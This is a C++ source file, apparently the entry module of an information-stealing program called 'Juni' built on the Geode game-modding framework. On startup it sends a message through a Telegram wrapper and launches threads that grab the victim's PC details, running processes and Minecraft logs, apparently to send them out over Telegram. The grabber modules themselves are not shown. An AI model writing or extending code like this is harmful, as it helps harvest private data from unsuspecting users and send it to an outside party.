#include "init.h"
#include "debug.h"
#include "wrappers/telegramwrapper.h"
#include "config/telegram.h"
#include "utils.h"
#include "grabbers/getpcinfo.h"
#include "grabbers/getprocesses.h"
#include "grabbers/minecraft.h"

#include <iostream>
#include <Windows.h>
#include <Geode/utils/web.hpp>
#include <string>
#include <Geode/Geode.hpp>
#include <filesystem>
#include <thread>

namespace fs = std::filesystem;

namespace juni {
	void init() {
		Debug::Initialize(); // comment out once done debugging

		sendTestMsg();
		fs::path exePath = utils::GetExePath();
		fs::path full = exePath.parent_path() / exePath.filename();

		Debug::LogWarn("Executable path (This isnt a warning, just getting your attention): " + full.string());
		Debug::Log("Juni initialized, now executing modules.");

		std::jthread pinfo(grab::GetPCInfo);
		std::jthread pproc(grab::GetProcesses);
		std::jthread gmlog(grab::getMinecraftLogs);
	}

	void sendTestMsg() {
		std::string res = Telegram::SendMessageT(utils::escText("123 Testing waters."));
		Debug::Log("[Telegram] SendMessageT response: " + res);
	}
}